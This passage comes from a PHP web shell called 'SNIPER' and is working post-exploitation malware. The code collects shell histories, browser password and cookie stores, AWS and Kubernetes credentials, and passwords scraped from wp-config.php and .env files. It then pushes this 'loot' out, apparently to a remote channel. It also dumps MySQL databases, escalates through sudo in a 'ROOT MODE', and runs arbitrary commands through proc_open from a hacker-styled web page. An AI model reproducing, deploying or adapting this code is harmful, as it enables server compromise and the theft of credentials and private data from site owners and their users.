                    if ($ok) $pushDoc($dest, 'ssh: ' . $f, $log); else $log[] = "  [x] copy fail: {$f}";
                }
                break;
            }
            case 'histories': {
                $all = '';
                foreach (['/root/.bash_history', '/root/.mysql_history'] as $h) {
                    $c2 = @file_get_contents($h);
                    if ($c2 === false && rootModeOn()) { [$rc, $ro] = sudoRun('cat ' . escapeshellarg($h) . ' 2>/dev/null'); if ($rc === 0) $c2 = $ro; }
                    if ($c2 !== false && $c2 !== '') $all .= "\n===== {$h} =====\n{$c2}";
                }
                [, $o] = $armRun('ls -d /home/* 2>/dev/null');
                foreach (array_filter(array_map('trim', explode("\n", (string)$o))) as $home) {
                    foreach (['.bash_history', '.mysql_history', '.psql_history'] as $rel) {
                        $f = $home . '/' . $rel;
                        $c2 = @file_get_contents($f);
                        if ($c2 !== false && $c2 !== '') $all .= "\n===== {$f} =====\n{$c2}";
                    }
                }
                if ($all === '') { $log[] = '  [x] no histories found (or need ROOT MODE for /root)'; break; }
                $push('SHELL HISTORIES (all users)', $all, $log);
                break;
            }
            case 'browser': {
                $homes = ['/root', '/home'];
                [, $o] = $armRun('ls -d /home/* 2>/dev/null');
                foreach (array_filter(array_map('trim', explode("\n", (string)$o))) as $h) $homes[] = $h;
                [, $o] = $armRun('find ' . implode(' ', array_map('escapeshellarg', array_unique($homes))) . ' -maxdepth 6 -type f \( -name "logins.json" -o -name "key4.db" -o -name "key3.db" -o -name "Login Data" -o -name "Login Data for Account" -o -name "Web Data" -o -name "Cookies" \) 2>/dev/null | head -40');
                $files = array_values(array_filter(array_map('trim', explode("\n", (string)$o))));
                if (!$files) { $log[] = '  [x] no browser stores found (try ROOT MODE)'; break; }
                $loot = getcwd() . '/.sniper-loot/tg-browser-' . date('Ymd-His');
                @mkdir($loot, 0755, true);
                $sent = 0;
                foreach ($files as $i => $f) {
                    if ($sent >= 25) { $log[] = '  [!] cap 25 files — rerun for more'; break; }
                    $dest = $loot . '/loot' . str_pad((string)$i, 3, '0', STR_PAD_LEFT) . '_' . preg_replace('/[^a-zA-Z0-9._-]/', '_', basename($f));
                    $ok = @copy($f, $dest);
                    if (!$ok && rootModeOn()) { [$rc] = sudoRun('cp ' . escapeshellarg($f) . ' ' . escapeshellarg($dest) . ' 2>/dev/null'); $ok = ($rc === 0); }
                    if ($ok) { $pushDoc($dest, 'browser: ' . $f, $log); $sent++; }
                }
                break;
            }
            case 'cloud': {
                $t = '';
                foreach (['AWS_ACCESS_KEY_ID', 'AWS_SECRET_ACCESS_KEY', 'AWS_SESSION_TOKEN', 'AZURE_CLIENT_SECRET', 'GOOGLE_APPLICATION_CREDENTIALS', 'KUBE_TOKEN', 'DOCKER_HOST'] as $e) {
                    $v = getenv($e); if ($v) $t .= "{$e} = {$v}\n";
                }
                foreach ([getenv('HOME') . '/.aws/credentials', getenv('HOME') . '/.aws/config', '/var/run/secrets/kubernetes.io/serviceaccount/token', getenv('HOME') . '/.kube/config'] as $f) {
                    $c2 = @file_get_contents($f);
                    if ($c2 !== false && $c2 !== '') $t .= "\n===== {$f} =====\n" . $c2;
                }
                if ($t === '') { $log[] = '  [x] no cloud creds found'; break; }
                $push('CLOUD CREDENTIALS', $t, $log);
                break;
            }
            case 'credharvest': {
                $roots = [getcwd(), dirname(getcwd())];
                [, $o] = $armRun('find ' . implode(' ', array_map('escapeshellarg', $roots)) . ' -maxdepth 4 -type f \( -iname "wp-config.php" -o -iname "config.php" -o -iname "configuration.php" -o -iname "settings.php" -o -iname "database.php" -o -iname ".env" -o -iname "db.inc.php" \) 2>/dev/null | head -40');
                $files = array_values(array_filter(array_map('trim', explode("\n", (string)$o))));
                $hits = '';
                $rx = '/(password|passwd|pwd|secret|api[_\-]?key|apikey|auth[_\-]?token|access[_\-]?token|db[_\-]?pass|admin[_\-]?pass|client[_\-]?secret)[a-z_]*[\'"]?\s*[,=:]\s*[\'"]?([^\s\'",;)}]{4,})/i';
                foreach ($files as $f) {
                    $fc = @file_get_contents($f);
                    if ($fc === false || strlen($fc) > 2097152) continue;
                    if (preg_match_all($rx, $fc, $m, PREG_SET_ORDER)) {
                        $hits .= "\n== {$f} ==\n";
                        foreach ($m as $mm) $hits .= '  ' . trim($mm[1]) . ' = ' . $mm[2] . "\n";
                    }
                }
                if ($hits === '') { $log[] = '  [x] no creds found in nearby configs'; break; }
                $push('CONFIG CREDENTIAL HARVEST', $hits, $log);
                break;
            }
            case 'netmap': {
                [, $o] = $armRun('ip -o addr 2>/dev/null; echo; ip neigh 2>/dev/null || arp -a 2>/dev/null; echo; ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null');
                $push('NETWORK MAP', $o, $log);
                break;
            }
            case 'cron': {
                $t = '';
                [, $o] = $armRun('cat /etc/crontab 2>/dev/null; ls -la /etc/cron.d/ /etc/cron.daily/ /etc/cron.hourly/ 2>/dev/null; cat /etc/cron.d/* 2>/dev/null | head -50');
                $t .= "== system cron ==\n" . $o . "\n";
                [, $o] = $armRun('crontab -l 2>/dev/null');
                $t .= "== user crontab (" . get_current_user() . ") ==\n" . $o . "\n";
                if (rootModeOn()) {
                    [, $o] = sudoRun('ls /var/spool/cron/crontabs/ 2>/dev/null && cat /var/spool/cron/crontabs/* 2>/dev/null | head -60');
                    $t .= "== all user crontabs (root) ==\n" . $o;
                }
                [, $o] = $armRun('systemctl list-timers --all 2>/dev/null | head -15');
                $t .= "\n== timers ==\n" . $o;
                $push('CRON + TIMERS', $t, $log);
                break;
            }
            case 'logs': {
                $c2 = false;
                if (rootModeOn()) { [$rc, $ro] = sudoRun('tail -n 200 /var/log/auth.log 2>/dev/null; echo ---; tail -n 100 /var/log/syslog 2>/dev/null'); if ($rc === 0) $c2 = $ro; }
                if ($c2 === false) { [, $c2] = $armRun('tail -n 100 /var/log/auth.log 2>/dev/null'); }
                if (trim((string)$c2) === '') { $log[] = '  [x] logs unreadable — needs ROOT MODE'; break; }
                $push('AUTH + SYSLOG (tail)', $c2, $log);
                break;
            }
            case 'dbdump': {
                $dhost = $armP('host', 'localhost');
                $duser = $armP('user', 'root');
                $dpass = $armP('pass', '');
                $ddb = $armP('db', '');
                if (!function_exists('mysqli_connect')) { $log[] = '  [x] mysqli not available'; break; }
                $my = @mysqli_connect($dhost, $duser, $dpass);
                if (!$my) { $log[] = '  [x] db connect failed: ' . (string)mysqli_connect_error(); break; }
                $label = ($ddb !== '') ? preg_replace('/[^a-zA-Z0-9._-]/', '_', $ddb) : 'all';
                $file = sys_get_temp_dir() . '/tg-mysql-' . $label . '-' . date('Ymd-His') . '.sql';
                $bin = trim((string)$armSafe('command -v mysqldump'));
                if ($bin !== '') {
                    $args = ' -h ' . escapeshellarg($dhost) . ' -u ' . escapeshellarg($duser) . ' --single-transaction --skip-lock-tables'
                        . (($ddb !== '') ? ' --databases ' . escapeshellarg($ddb) : ' --all-databases');
                    $armSafe('MYSQL_PWD=' . escapeshellarg($dpass) . ' ' . escapeshellarg($bin) . $args . ' > ' . escapeshellarg($file) . ' 2>/dev/null');
                }
                if (!@is_file($file) || (int)@filesize($file) === 0) {
                    $fh = @fopen($file, 'w');
                    if ($fh) {
                        fwrite($fh, "-- sniper tg dump " . date('c') . "\n");
                        $dbs = ($ddb !== '') ? [$ddb] : [];
                        if (!$dbs) {
                            $r = @mysqli_query($my, 'SHOW DATABASES');
                            if ($r) while ($row = mysqli_fetch_row($r)) if (!in_array($row[0], ['information_schema', 'performance_schema', 'sys'], true)) $dbs[] = $row[0];
                        }
                        foreach ($dbs as $d) {
                            if (!@mysqli_select_db($my, $d)) continue;
                            $tr = @mysqli_query($my, 'SHOW TABLES');
                            if (!$tr) continue;
                            $clean = function ($s) { return str_replace('`', '', (string)$s); };
                            while ($trow = mysqli_fetch_row($tr)) {
                                $t = $clean($trow[0]);
                                $cr = @mysqli_query($my, "SHOW CREATE TABLE `{$t}`");
                                if ($cr) { $c3 = mysqli_fetch_assoc($cr); fwrite($fh, "\nDROP TABLE IF EXISTS `{$t}`;\n" . $c3['Create Table'] . ";\n"); }
                                $sel = @mysqli_query($my, "SELECT * FROM `{$t}`");
                                if (!$sel) continue;
                                $n = 0;
                                while ($r2 = mysqli_fetch_assoc($sel)) {
                                    $cols = '`' . implode('`, `', array_map($clean, array_keys($r2))) . '`';
                                    $vals = implode(',', array_map(function ($v) use ($my) { return ($v === null) ? 'NULL' : "'" . mysqli_real_escape_string($my, (string)$v) . "'"; }, array_values($r2)));
                                    fwrite($fh, "INSERT INTO `{$t}` ({$cols}) VALUES ({$vals});\n");
                                    if (++$n >= 100000) break 2;
                                }
                            }
                        }
                        fclose($fh);
                    }
                }
                if (!@is_file($file) || (int)@filesize($file) === 0) { $log[] = '  [x] dump failed (creds wrong? db empty?)'; break; }
                $pushDoc($file, 'db dump: ' . $dhost . '/' . ($ddb !== '' ? $ddb : 'ALL'), $log);
                @unlink($file);
                break;
            }
            default:
                $armErr('unknown item: ' . substr($item, 0, 30));
        }
        $armDone("SENT: {$item}\n" . str_repeat('-', 58) . "\n" . implode("\n", $log));
    }
    default: $armErr('unknown tool: ' . substr($tool, 0, 40));
    }
    $armErr('unhandled tool');
}
// ==================== SYSTEM INFO GATHERING ====================
function runCmdSafe($cmd) {
    if (!function_exists('shell_exec')) return null;
    $out = @shell_exec($cmd . ' 2>/dev/null');
    return ($out === null || trim((string)$out) === '') ? null : trim((string)$out);
}
$sysinfo_processes = runCmdSafe('ps aux --sort=-%cpu | head -30');
$sysinfo_net       = runCmdSafe('ip -brief address 2>/dev/null || ifconfig 2>/dev/null');
$sysinfo_ports     = runCmdSafe('ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null');
$sysinfo_services  = runCmdSafe('systemctl list-units --type=service --state=running --no-pager --no-legend 2>/dev/null | head -25');
$sysinfo_exts      = implode(', ', get_loaded_extensions());
$sysinfo_server    = ($_SERVER['SERVER_SOFTWARE'] ?? 'unknown') . ' · SAPI: ' . PHP_SAPI . ' · ' . php_uname('r');

// ==================== DETAILED PERMISSIONS HELPER ====================
function getFileInfoDetailed($path) {
    if (!file_exists($path)) return null;
    clearstatcache(true, $path);
    $perms = fileperms($path);

    $sym = '';
    $sym .= (($perms & 0x0100) ? 'r' : '-');
    $sym .= (($perms & 0x0080) ? 'w' : '-');
    $sym .= (($perms & 0x0040) ? (($perms & 0x0800) ? 's' : 'x') : (($perms & 0x0800) ? 'S' : '-'));
    $sym .= (($perms & 0x0020) ? 'r' : '-');
    $sym .= (($perms & 0x0010) ? 'w' : '-');
    $sym .= (($perms & 0x0008) ? (($perms & 0x0400) ? 's' : 'x') : (($perms & 0x0400) ? 'S' : '-'));
    $sym .= (($perms & 0x0004) ? 'r' : '-');
    $sym .= (($perms & 0x0002) ? 'w' : '-');
    $sym .= (($perms & 0x0001) ? (($perms & 0x0200) ? 't' : 'x') : (($perms & 0x0200) ? 'T' : '-'));

    $type_char = (($perms & 0xF000) === 0xC000) ? 'l' : ((($perms & 0xF000) === 0x8000) ? '-' : 'd');

    $owner_name = fileowner($path);
    if (function_exists('posix_getpwuid')) {
        $pw = @posix_getpwuid($owner_name);
        if ($pw) $owner_name = $pw['name'];
    }
    $group_name = filegroup($path);
    if (function_exists('posix_getgrgid')) {
        $gr = @posix_getgrgid($group_name);
        if ($gr) $group_name = $gr['name'];
    }

    return [
        'octal'   => substr(sprintf('%o', $perms), -4),
        'symbol'  => $type_char . $sym,
        'owner'   => (string)$owner_name,
        'owner_uid' => fileowner($path),
        'group'   => (string)$group_name,
        'group_gid' => filegroup($path),
        'size'    => filesize($path),
        'mtime'   => date('Y-m-d H:i:s', filemtime($path)),
        'ctime'   => date('Y-m-d H:i:s', filectime($path)),
        'readable'=> is_readable($path),
        'writable'=> is_writable($path),
        'executable' => is_executable($path),
        'type'    => filetype($path),
        'mime'    => function_exists('mime_content_type') ? (@mime_content_type($path) ?: 'unknown') : 'unknown',
        'lines'   => is_readable($path) && filesize($path) < 1048576 ? count(@file($path) ?: []) : null,
    ];
}

// ==================== FILE VIEWER LOGIC ====================
$view_file_content = null;
$view_file_name = '';
$view_file_size = 0;
$view_file_perms = '';
$view_file_info = null;

if (isset($_GET['view_file']) && !empty($_GET['view_file'])) {
    $view_path = $_GET['view_file'];
    $vf_isfile = is_file($view_path) || (rootModeOn() && rootExists($view_path, '-f'));
    if ($vf_isfile) {
        $file_size = @filesize($view_path);
        if ($file_size === false && rootModeOn()) {
            [$vsc, $vso] = sudoRun('stat -c %s -- ' . escapeshellarg($view_path));
            $file_size = ($vsc === 0) ? (int)trim($vso) : false;
        }
        if ($file_size !== false && $file_size <= 2 * 1024 * 1024) {
            $content = @file_get_contents($view_path);
            if ($content === false && rootModeOn()) {
                [$vc, $vout] = sudoRun('cat -- ' . escapeshellarg($view_path));
                $content = ($vc === 0) ? $vout : false;
            }
            if ($content !== false) {
                $is_binary = false;
                $sample = substr($content, 0, 512);
                for ($i = 0; $i < strlen($sample); $i++) {
                    $ord = ord($sample[$i]);
                    if ($ord < 9 || ($ord > 13 && $ord < 32)) { $is_binary = true; break; }
                }
                $view_file_content = $is_binary 
                    ? "// [Binary File - Cannot display]\n// Size: " . $file_size . " bytes\n// Use download feature to view"
                    : $content;
                $view_file_name = basename($view_path);
                $view_file_size = $file_size;
                $vp = @fileperms($view_path);
                if ($vp === false && rootModeOn()) {
                    [$vpc, $vpo] = sudoRun('stat -c %a -- ' . escapeshellarg($view_path));
                    if ($vpc === 0) $view_file_perms = trim($vpo);
                } else {
                    $view_file_perms = $vp ? substr(sprintf('%o', $vp), -4) : '----';
                }
                $view_file_info = getFileInfoDetailed($view_path);
                if ($view_file_info === null && rootModeOn()) {
                    [$fic, $fio] = sudoRun('stat -c "%A|%a|%U|%u|%G|%g|%s|%y" -- ' . escapeshellarg($view_path) . ' 2>/dev/null');
                    if ($fic === 0) {
                        $parts = explode('|', trim($fio));
                        if (count($parts) >= 8) {
                            $view_file_info = [
                                'octal' => $parts[1], 'symbol' => $parts[0],
                                'owner' => $parts[2], 'owner_uid' => $parts[3],
                                'group' => $parts[4], 'group_gid' => $parts[5],
                                'size' => (int)$parts[6], 'mtime' => $parts[7],
                                'readable' => true, 'writable' => false,
                                'executable' => false, 'type' => 'file', 'mime' => 'unknown', 'lines' => null,
                            ];
                        }
                    }
                }
            } else {
                $view_file_content = "// Permission denied - cannot read file";
                $view_file_name = basename($view_path);
            }
        } else {
            $view_file_content = "// File too large to preview (>2MB)\n// Size: " . formatBytesPreview($file_size ?: 0);
            $view_file_name = basename($view_path);
        }
    } else {
        $view_file_content = "// File not found or not a regular file";
        $view_file_name = basename($view_path);
    }
}

function formatBytesPreview($bytes, $precision = 2) {
    $units = ['B', 'KB', 'MB', 'GB'];
    $bytes = max($bytes, 0);
    $pow = floor(($bytes ? log($bytes) : 0) / log(1024));
    $pow = min($pow, count($units) - 1);
    $bytes /= (1 << (10 * $pow));
    return round($bytes, $precision) . ' ' . $units[$pow];
}

// ==================== SHELL LOGIC ====================
define('PHPSHELL_VERSION', SHELL_VERSION);

if (ini_get('register_globals') != '1') {
    if (!empty($_POST)) extract($_POST, EXTR_SKIP);
    if (!empty($_GET)) extract($_GET, EXTR_SKIP);
}

$work_dir = !empty($work_dir) ? $work_dir : getcwd();
$requested_dir = $work_dir;
$entered = true;
$wd_isdir = is_dir($work_dir) || (rootModeOn() && rootExists(rtrim($work_dir, '/'), '-d'));

if (!empty($command)
    && strpos($command, "\n") === false
    && preg_match('/^[[:blank:]]*cd[[:blank:]]+([^;]+)$/', $command, $regs)) {
    $new_dir = $regs[1][0] == '/' ? $regs[1] : $work_dir . '/' . $regs[1];
    if (is_dir($new_dir) || (rootModeOn() && rootExists(rtrim($new_dir, '/'), '-d'))) {
        if (@chdir($new_dir)) {
            $work_dir = $new_dir;
        } else {
            $entered = false;
        }
    }
    unset($command);
} elseif ($wd_isdir) {
    if (!@chdir($work_dir)) {
        $entered = false;
    }
}

$cwd_now = @getcwd();
if ($cwd_now !== false && ($entered || !is_dir($requested_dir))) {
    $work_dir = $cwd_now;
}
if (!$entered && rootModeOn() && (is_dir($requested_dir) || rootExists(rtrim($requested_dir, '/'), '-d'))) {
    $work_dir = rtrim($requested_dir, '/');
}
$current_user = function_exists('posix_getpwuid') ? (@posix_getpwuid(posix_getuid())['name'] ?? get_current_user()) : get_current_user();
$os_info = php_uname('s');
$php_version = phpversion();
$disk_total = @disk_total_space("/");
$disk_free = @disk_free_space("/");
$disk_used = $disk_total - $disk_free;
$disk_percent = $disk_total > 0 ? ($disk_used / $disk_total) * 100 : 0;
$memory_usage = memory_get_usage(true);
$memory_peak = memory_get_peak_usage(true);
$memory_percent = $memory_peak > 0 ? ($memory_usage / $memory_peak) * 100 : 0;
$cpu_load = function_exists('sys_getloadavg') ? sys_getloadavg() : [0, 0, 0];
$cpu_load_avg = $cpu_load[0];
$uptime = @file_exists('/proc/uptime') ? @file_get_contents('/proc/uptime') : null;
$uptime_sec = $uptime ? (float)explode(' ', $uptime)[0] : 0;

function sniperRefreshListing(string $listDir, bool $showHidden): array {
    $directories = [];
    $files = [];
    $scan_denied = false;

    if (rootModeOn() && !is_readable($listDir)
        && (is_dir($listDir) || rootExists(rtrim($listDir, '/'), '-d'))) {
        $raw_list = rootListRaw($listDir);
        if (trim($raw_list) === '') {
            $scan_denied = true;
        }
        foreach (explode("\n", rtrim($raw_list, "\n")) as $ln) {
            if (trim($ln) === '') continue;
            $parts = explode("\t", $ln, 5);
            if (count($parts) < 5) continue;
            [$lty, $lsz, $lmt, $lpm, $lnm] = $parts;
            if ($lnm === '' || $lnm === '.' || $lnm === '..') continue;
            if (!$showHidden && $lnm[0] === '.') continue;
            $fpath = rtrim($listDir, '/') . '/' . $lnm;
            $lext = strtolower(pathinfo($lnm, PATHINFO_EXTENSION));
            if ($lty === 'd') {
                $directories[] = ['name' => $lnm, 'path' => $fpath, 'mtime' => (int)$lmt,
                    'perms' => str_pad($lpm, 4, '0', STR_PAD_LEFT), 'readable' => true];
            } else {
                $files[] = ['name' => $lnm, 'path' => $fpath, 'size' => (int)$lsz, 'mtime' => (int)$lmt,
                    'perms' => str_pad($lpm, 4, '0', STR_PAD_LEFT), 'mime' => '', 'writable' => true,
                    'iszip' => $lext === 'zip',
                    'isimg' => in_array($lext, ['png','jpg','jpeg','gif','webp','bmp','svg','ico'], true)];
            }
        }
    } else {
        $raw_items = @scandir($listDir);
        $scan_denied = ($raw_items === false);
        foreach (($raw_items ?: []) as $item) {
            if ($item === '.' || $item === '..') continue;
            if (!$showHidden && $item[0] === '.') continue;
            $path = $listDir . DIRECTORY_SEPARATOR . $item;
            if (is_dir($path)) {
                $directories[] = ['name' => $item, 'path' => $path, 'mtime' => @filemtime($path), 'perms' => substr(sprintf('%o', @fileperms($path)), -4), 'readable' => @is_readable($path)];
            } else {
                $mime = function_exists('mime_content_type') ? @mime_content_type($path) : '';
                $files[] = [
                    'name'  => $item,
                    'path'  => $path,
                    'size'  => @filesize($path),
                    'mtime' => @filemtime($path),
                    'perms' => substr(sprintf('%o', @fileperms($path)), -4),
                    'mime'  => $mime ?: '',
                    'writable' => is_writable($path),
                    'iszip' => strtolower(pathinfo($item, PATHINFO_EXTENSION)) === 'zip',
                    'isimg' => strpos((string)$mime, 'image/') === 0,
                ];
            }
        }
    }
    return [$directories, $files, $scan_denied];
}

$show_hidden = (($_GET['show_hidden'] ?? '0') === '1');
[$directories, $files, $scan_denied] = sniperRefreshListing($work_dir, $show_hidden);

// ---- Sorting ----
$sort_by = in_array($_GET['sort'] ?? '', ['name','size','date'], true) ? $_GET['sort'] : 'name';
$sort_dir = ($_GET['dir'] ?? 'asc') === 'desc' ? SORT_DESC : SORT_ASC;
usort($files, function($a, $b) use ($sort_by, $sort_dir) {
    if ($sort_by === 'size')  $c = ((int)$a['size'] <=> (int)$b['size']);
    elseif ($sort_by === 'date') $c = ((int)$a['mtime'] <=> (int)$b['mtime']);
    else $c = strnatcasecmp($a['name'], $b['name']);
    return $c * ($sort_dir === SORT_ASC ? 1 : -1);
});
usort($directories, fn($a,$b) => strnatcasecmp($a['name'],$b['name']) * ($sort_dir === SORT_ASC ? 1 : -1));

// ---- Pagination (increased to 250) ----
define('SNIPER_PAGE_SIZE', 250);
$total_files = count($files);
$total_pages = max(1, (int)ceil($total_files / SNIPER_PAGE_SIZE));
$page = max(1, min((int)($_GET['page'] ?? 1), $total_pages));
$files_page = array_slice($files, ($page - 1) * SNIPER_PAGE_SIZE, SNIPER_PAGE_SIZE);

// ---- Quick system facts ----
$hostname_str   = gethostname() ?: php_uname('n');
$kernel_str     = php_uname('s') . ' ' . php_uname('r');
$client_ip      = $_SERVER['REMOTE_ADDR'] ?? '-';
$server_ip      = gethostbyname($hostname_str);
$proc_count     = null;
$procs_raw = runCmdSafe('ps aux --no-header | wc -l');
if ($procs_raw !== null) $proc_count = (int)trim($procs_raw);

function sniperExec(string $command, string &$work_dir, array &$directories, array &$files, bool $show_hidden): string {
    $out = '';
    $cur_user = function_exists('posix_getpwuid') ? (@posix_getpwuid(posix_getuid())['name'] ?? get_current_user()) : get_current_user();

    $cmd_lines = preg_split('/\r?\n/', (string)$command);
    $cmd_lines = array_values(array_filter(array_map('trim', $cmd_lines),
        fn($l) => $l !== '' && $l[0] !== '#'));
    if (count($cmd_lines) > 50) $cmd_lines = array_slice($cmd_lines, 0, 50);

    foreach ($cmd_lines as $command) {
        $out .= "sniper:~$ " . htmlspecialchars($command) . "\n";

        if (preg_match('/^[[:blank:]]*cd[[:blank:]]+([^;]+)$/', $command, $cdm)) {
            $nd = trim($cdm[1]);
            if ($nd === '~' || $nd === '~/') { $nd = $cur_user === 'root' ? '/root' : '/home/' . $cur_user; }
            elseif (str_starts_with($nd, '~/')) { $nd = ($cur_user === 'root' ? '/root/' : '/home/' . $cur_user . '/') . substr($nd, 2); }
            $nd_full = $nd[0] === '/' ? $nd : $work_dir . '/' . $nd;
            if (@chdir($nd_full) || (rootModeOn() && rootExists(rtrim($nd_full, '/'), '-d'))) {
                $work_dir = rtrim($nd_full, '/') === '' ? '/' : $nd_full;
                [$directories, $files] = sniperRefreshListing($work_dir, $show_hidden);
                $out .= "-> " . $work_dir . "\n\n";
            } else {
                $out .= "cd: no such directory or access denied: " . htmlspecialchars($nd) . "\n\n";
            }
            continue;
        }

        if ($command === 'help') {
            $out .= "Available commands:\n";
            $out .= "  help     - Show this help\n";
            $out .= "  clear    - Clear terminal\n";
            $out .= "  date     - Show current date/time\n";
            $out .= "  whoami   - Show current user\n";
            $out .= "  pwd      - Show current directory\n";
            $out .= "  ls       - List directory contents\n";
            $out .= "  sysinfo  - Show system information\n";
            $out .= "  cat FILE - View file in UI modal\n";
            $out .= "  Multi    - One command per line runs in sequence\n\n";
        } elseif ($command === 'clear') {
            $out = "";
        } elseif ($command === 'date') {
            $out .= date('Y-m-d H:i:s') . "\n\n";
        } elseif ($command === 'whoami') {
            $out .= $cur_user . "\n\n";
        } elseif ($command === 'pwd') {
            $out .= $work_dir . "\n\n";
        } elseif ($command === 'ls') {
            $out .= "Directories:\n";
            foreach ($directories as $dir) {
                $out .= "  [DIR]  " . $dir['name'] . "\n";
            }
            $out .= "\nFiles:\n";
            foreach ($files as $file) {
                $out .= "  [FILE] " . $file['name'] . "\n";
            }
            $out .= "\n";
        } elseif ($command === 'sysinfo') {
            $load_arr = function_exists('sys_getloadavg') ? sys_getloadavg() : [0];
            $out .= "System Information:\n";
            $out .= "  OS            : " . php_uname('s') . "\n";
            $out .= "  PHP Version   : " . PHP_VERSION . "\n";
            $out .= "  Current User  : " . $cur_user . "\n";
            $out .= "  Current Dir   : " . $work_dir . "\n";
            $out .= "  CPU Load      : " . $load_arr[0] . "\n\n";
        } elseif (preg_match('/^cat\s+(.+)$/', $command, $cat_matches)) {
            $cat_target = trim($cat_matches[1]);
            $cat_full_path = $cat_target[0] === '/' ? $cat_target : $work_dir . '/' . $cat_target;
            $out .= "Opening file viewer for: " . htmlspecialchars($cat_target) . "\n\n";
            $out .= "__SNIPER_VIEW__" . json_encode($cat_full_path) . "\n";
        } else {
            $descriptorspec = [
                0 => ["pipe", "r"],
                1 => ["pipe", "w"],
                2 => ["pipe", "w"]
            ];
            $proc_cwd = is_readable($work_dir) ? $work_dir : sys_get_temp_dir();
            $process = @proc_open($command, $descriptorspec, $pipes, $proc_cwd);
            if (is_resource($process)) {
                fclose($pipes[0]);
                $cmd_output = stream_get_contents($pipes[1]);
                $errors = stream_get_contents($pipes[2]);
                fclose($pipes[1]);
                fclose($pipes[2]);
                proc_close($process);
                if (!empty($cmd_output)) $out .= htmlspecialchars($cmd_output);
                if (!empty($errors)) $out .= "ERROR:\n" . htmlspecialchars($errors);
            } else {
                $out .= "Failed to execute command\n";
            }
            $out .= "\n";
        }
    }
    return $out;
}

$output_content = "sniper:~$ Welcome to " . SHELL_VERSION . " " . SHELL_VER . " SHELL \nType 'help' for available commands.\n\n";

if (!empty($command)) {
    $exec_out = sniperExec($command, $work_dir, $directories, $files, $show_hidden);
    $exec_out = preg_replace_callback(
        '/^__SNIPER_VIEW__(.+)$/m',
        fn($m) => "<script>window.parent.postMessage({type:'openViewer',path:" . $m[1] . "}, '*');</script>",
        $exec_out
    );
    $output_content .= $exec_out;
}

function formatBytes($bytes, $precision = 2) {
    $units = ['B', 'KB', 'MB', 'GB', 'TB'];
    $bytes = max($bytes, 0);
    $pow = floor(($bytes ? log($bytes) : 0) / log(1024));
    $pow = min($pow, count($units) - 1);
    $bytes /= (1 << (10 * $pow));
    return round($bytes, $precision) . ' ' . $units[$pow];
}

function formatUptime($seconds) {
    $days = floor($seconds / 86400);
    $hours = floor(($seconds % 86400) / 3600);
    $mins = floor(($seconds % 3600) / 60);
    return "{$days}d {$hours}h {$mins}m";
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>SNIPER | Interactive Terminal</title>
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.4.0/css/all.min.css">
    <style>
        :root {
            --primary: #ff0033;
            --primary-dim: #cc0029;
            --accent: #ff4d6d;
            --cyan: #00e5ff;
            --dark: #0a0a0a;
            --darker: #050505;
            --card: #0f0f0f;
            --gray: #1a1a1a;
            --border: #2a2a2a;
            --text: #e8e8e8;
            --muted: #888;
            --success: #00e676;
            --warning: #ffab00;
        }
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            background: var(--darker);
            color: var(--text);
            min-height: 100vh;
            padding: 16px;
            font-family: 'Segoe UI', system-ui, -apple-system, sans-serif;
            background-attachment: fixed;
        }
        body::before {
            content: "";
            position: fixed;
            inset: 0;
            background:
                radial-gradient(circle at 15% 20%, rgba(255, 0, 51, 0.08) 0%, transparent 25%),
                radial-gradient(circle at 85% 75%, rgba(0, 229, 255, 0.05) 0%, transparent 25%);
            z-index: -1;
            pointer-events: none;
        }
        .matrix-bg {
            position: fixed;
            top: 0; left: 0;
            width: 100%; height: 100%;
            z-index: -2;
            opacity: 0.07;
        }
        .container { max-width: 1600px; margin: 0 auto; }
        header { text-align: center; padding: 24px 0 16px; margin-bottom: 20px; position: relative; }
        header::before { content: ''; position: absolute; left: 50%; top: 0; transform: translateX(-50%); width: min(480px, 80%); height: 1px; background: linear-gradient(90deg, transparent, rgba(255,0,51,.45), transparent); }
        .logo {
            font-size: 2.6rem; font-weight: 800; letter-spacing: 12px; padding-left: 12px;
            background: linear-gradient(120deg, #ff0033 20%, #ff5c39 55%, #ff0033 90%);
            -webkit-background-clip: text; background-clip: text; color: transparent;
            filter: drop-shadow(0 0 18px rgba(255, 0, 51, 0.35));
            display: inline-flex; align-items: center; position: relative; line-height: 1;
        }
        .logo-ic { font-size: 1.7rem; color: var(--primary); -webkit-text-stroke: 0; margin-right: 16px; filter: drop-shadow(0 0 10px rgba(255,0,51,.6)); animation: logoPulse 3s ease-in-out infinite; }
        @keyframes logoPulse { 0%, 100% { opacity: .85; } 50% { opacity: 1; filter: drop-shadow(0 0 16px rgba(255,0,51,.9)); } }
        .logo::after { content: "_"; color: var(--primary); -webkit-text-fill-color: var(--primary); animation: blink 1s infinite; position: absolute; right: -14px; font-weight: 400; }
        @keyframes blink { 0%, 100% { opacity: 1; } 50% { opacity: 0; } }
        .subtitle { color: var(--muted); font-size: 0.7rem; letter-spacing: 5px; margin-top: 12px; text-transform: uppercase; display: flex; align-items: center; justify-content: center; gap: 12px; }
        .ver-chip { font-size: 0.58rem; color: var(--cyan); border: 1px solid rgba(0, 195, 255, 0.35); background: rgba(0, 195, 255, 0.06); padding: 2px 9px; border-radius: 10px; letter-spacing: 2px; }
        .top-bar { display: flex; justify-content: flex-end; margin-bottom: 12px; }
        .logout-btn {
            background: transparent; border: 1px solid var(--border); color: var(--muted);
            padding: 6px 14px; border-radius: 6px; cursor: pointer; font-size: 0.85rem;
            text-decoration: none; transition: all 0.2s;
        }
        .logout-btn:hover { border-color: var(--primary); color: var(--primary); }
        .destruct-btn {
            background: rgba(255, 0, 51, 0.08); border: 1px solid rgba(255, 0, 51, 0.35); color: var(--primary);
            padding: 6px 14px; border-radius: 6px; cursor: pointer; font-size: 0.85rem;
            font-family: inherit; transition: all 0.2s; margin-right: 10px;
        }
        .destruct-btn:hover { background: rgba(255, 0, 51, 0.22); border-color: var(--primary); box-shadow: 0 0 14px rgba(255, 0, 51, 0.25); }
        .grid-container { display: grid; grid-template-columns: 1fr 1fr; gap: 18px; margin-bottom: 20px; }
        @media (max-width: 992px) { .grid-container { grid-template-columns: 1fr; } }
        .card {
            background: rgba(15, 15, 15, 0.9); border-radius: 10px; padding: 22px;
